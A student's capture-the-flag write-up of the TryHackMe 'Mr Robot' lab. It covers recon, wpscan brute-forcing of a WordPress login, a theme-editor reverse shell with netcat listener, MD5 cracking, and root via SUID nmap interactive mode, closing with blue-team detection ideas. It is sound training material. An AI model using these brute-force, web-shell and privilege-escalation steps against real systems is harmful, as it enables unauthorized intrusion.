# Mr Robot — TryHackMe

| Field | Value |
|---|---|
| Platform | TryHackMe |
| Difficulty | Medium |
| Category | Web → Linux PE |
| Date solved | 2024-10-09 |
| Time spent | ~3h |
| Author | Sofia Dubchak (KPI ФТІ Cybersecurity '25) |

## Going in

I picked Mr Robot during exam-prep week because the show is a re-watch comfort and I wanted a familiar-themed room as a study-break. (Yes, this is a justification for procrastination dressed up as professional development. I'm being honest with my notes.)

The room has three flags hidden across the box and the difficulty curve is genuinely educational: web fingerprinting → wordlist-based attack → wordpress shell-upload → linux PE through an old SUID trick. Real intermediate territory, not toy-easy.

## Recon

```bash
sudo nmap -p- -sC -sV -oN nmap-mrrobot $IP
```

```
22/tcp filtered ssh
80/tcp open    http  Apache httpd
443/tcp open   https Apache httpd (self-signed)
```

Port 80 hosts what looks like an interactive Mr Robot promo page — typewritten boot-up animation, terminal-themed, fully static. Pretty.

`/robots.txt`:

```
User-agent: *
fsocity.dic
key-1-of-3.txt
```

Two filenames. One looks like a wordlist (`fsocity.dic`), the other is clearly the first flag.

```bash
curl http://$IP/key-1-of-3.txt
# <flag-1>
```

First flag — free.

```bash
wget http://$IP/fsocity.dic
wc -l fsocity.dic
# 858160
```

860 thousand lines. Enormous. But there's a tell: dictionaries that include massive numbers of duplicate entries are common in CTF. Sort + uniq:

```bash
sort fsocity.dic | uniq > fsocity-dedup.dic
wc -l fsocity-dedup.dic
# 11451
```

11,451 unique words. Much more manageable for any brute-force operation.

A directory scan caught the WordPress install:

```bash
gobuster dir -u http://$IP/ -w /usr/share/wordlists/dirb/common.txt
```

```
/wp-login.php  (Status: 200)
/wp-admin      (Status: 301)
/wp-content    (Status: 301)
/wp-includes   (Status: 301)
```

WordPress. Let's see what version:

```bash
wpscan --url http://$IP/ --enumerate u
```

WordPress version + a list of users — the username `elliot` jumped out as the obvious option.

## Foothold — wpscan password brute, theme-editor RCE

Try `elliot` against the deduped wordlist. WordPress login forms famously give different error messages for "invalid username" vs "invalid password" — useful for confirming the username is real before brute-forcing the password.

```bash
wpscan --url http://$IP/ --usernames elliot --passwords fsocity-dedup.dic --max-threads 10
```

After ~6 minutes wpscan landed:

```
[+] Username: elliot, Password: ER28-0652
```

Login through `/wp-login.php`. Got admin dashboard.

WordPress admin → theme editor → edit `404.php` of the active theme → paste a PHP reverse shell. The "edit theme files" feature exists for legitimate site customisation; in the hands of an admin user it's RCE-by-design. Save → trigger the modified template by visiting any URL that 404s:

```bash
# listener
nc -lnvp 4444

# trigger
curl http://$IP/ololololo
```

Caught shell as `daemon`:

```
$ id
uid=1(daemon) gid=1(daemon) groups=1(daemon)
```

(Apache running as daemon — slightly unusual; usually `www-data` on Debian/Ubuntu.)

Proper TTY upgrade:

```bash
python -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm-256color
stty raw -echo; fg
```

Found `key-2-of-3.txt` in `/home/robot/`:

```
$ ls -la /home/robot/
-r--------  1 robot robot   33 Nov 13  2015 key-2-of-3.txt
-rw-r--r--  1 robot robot   39 Nov 13  2015 password.raw-md5
```

`key-2-of-3.txt` is mode 0400 — only readable by `robot`. But `password.raw-md5` is world-readable:

```bash
cat /home/robot/password.raw-md5
# robot:c3fcd3d76192e4007dfb496cca67e13b
```

MD5 hash. Crack it:

```bash
echo c3fcd3d76192e4007dfb496cca67e13b > h.md5
john --wordlist=/usr/share/wordlists/rockyou.txt --format=raw-md5 h.md5
# (cracks within seconds — it's "abcdefghijklmnopqrstuvwxyz")
```

`su robot`, paste the cracked password, read `key-2-of-3.txt`. Second flag.

## Privilege escalation — nmap interactive mode

`find / -perm -4000 -type f 2>/dev/null`:

```
/bin/ping
/bin/su
/usr/bin/sudo
/usr/local/bin/nmap     <-- this one
...
```

Old `nmap` (pre-5.21) has an `--interactive` mode that drops into a primitive shell — and if the binary is SUID, that shell inherits root. The "interactive shell" feature was removed in 2009-ish but old vulnerable boxes still ship the legacy binary specifically for this room's PE.

```bash
robot@linux:~$ /usr/local/bin/nmap --interactive

Starting Nmap V. 3.81 ( https://nmap.org )
Welcome to Interactive Mode -- press h <enter> for help

nmap> !sh
sh-3.2# id
uid=1002(robot) gid=1002(robot) euid=0(root) groups=1002(robot)
sh-3.2# cat /root/key-3-of-3.txt
<flag-3>
```

Three flags collected.

## What I learned

**1. CTF-style "huge wordlists" are usually bloated with duplicates.** Always `sort | uniq` before brute-forcing — saves hours and sometimes makes a brute go from "infeasible" to "minutes". For wpscan specifically, the `--max-threads` setting and HTTP-level rate limit on the target matter more than wordlist size; 10 threads against the dedup'd list completed in 6 minutes.

**2. Old SUID-binary tricks (`nmap --interactive`, `find -exec`, etc.) still pop up in beginner CTFs.** Worth remembering even though no modern distro ships nmap SUID anymore. The general lesson: enumerate SUIDs, cross-reference each one against GTFOBins. Adding to my linux-ir-cheatsheet:

```bash
# Bash one-liner to check each SUID against GTFOBins inventory
for f in $(find / -perm -4000 -type f 2>/dev/null); do
  basename=$(basename "$f")
  # check against local copy of GTFOBins index, or just print for manual lookup
  echo "$f -> https://gtfobins.github.io/gtfobins/$basename/"
done
```

**3. WordPress theme-editor + admin login is RCE by design.** This isn't a vulnerability per se — it's a feature for legitimate customisation. The blue-team takeaway: any WordPress admin password is one credential away from full server RCE. Detection rules for SOC use should include:
- `wp-content/themes/<theme>/<file>.php` modification by interactive shell processes (not the wp-cli or the editor itself)
- POST to `/wp-admin/theme-editor.php` or `/wp-admin/plugin-editor.php` from non-admin source IPs
- Any spawn of `bash`, `sh`, `python` with parent process `apache2` / `php-fpm`

## Things I tried that didn't work

- **Brute-forced wpscan against the original 858k-line dictionary first** — I lost about 20 minutes before suspicion crept in and I checked the dedup ratio. Lesson: always inspect a dictionary before using it.
- **Tried `find -exec` for PE before checking nmap-interactive** — `find` was on the SUID list but didn't work on this kernel for the specific exploit pattern I tried. Spent 10 minutes debugging before checking the rest of the list.
- **Forgot to upgrade the TTY before `su robot`** — got an `su: must be run from a terminal` error. Quick PTY upgrade fixed it. Always upgrade the shell before running interactive commands like `su`, `sudo -i`, `passwd`, etc.

## References

- GTFOBins entry for nmap covers the `--interactive` and `--script` PE primitives.
- Mr Robot the show is an actual decent introduction to the conceptual side of intrusion: lateral thinking, social engineering, OPSEC failures. The room earns the theme.

Solid medium room. Three distinct lessons (WordPress wordlist brute, MD5 fast-crack, SUID nmap PE), realistic shape for someone moving from easy to medium.
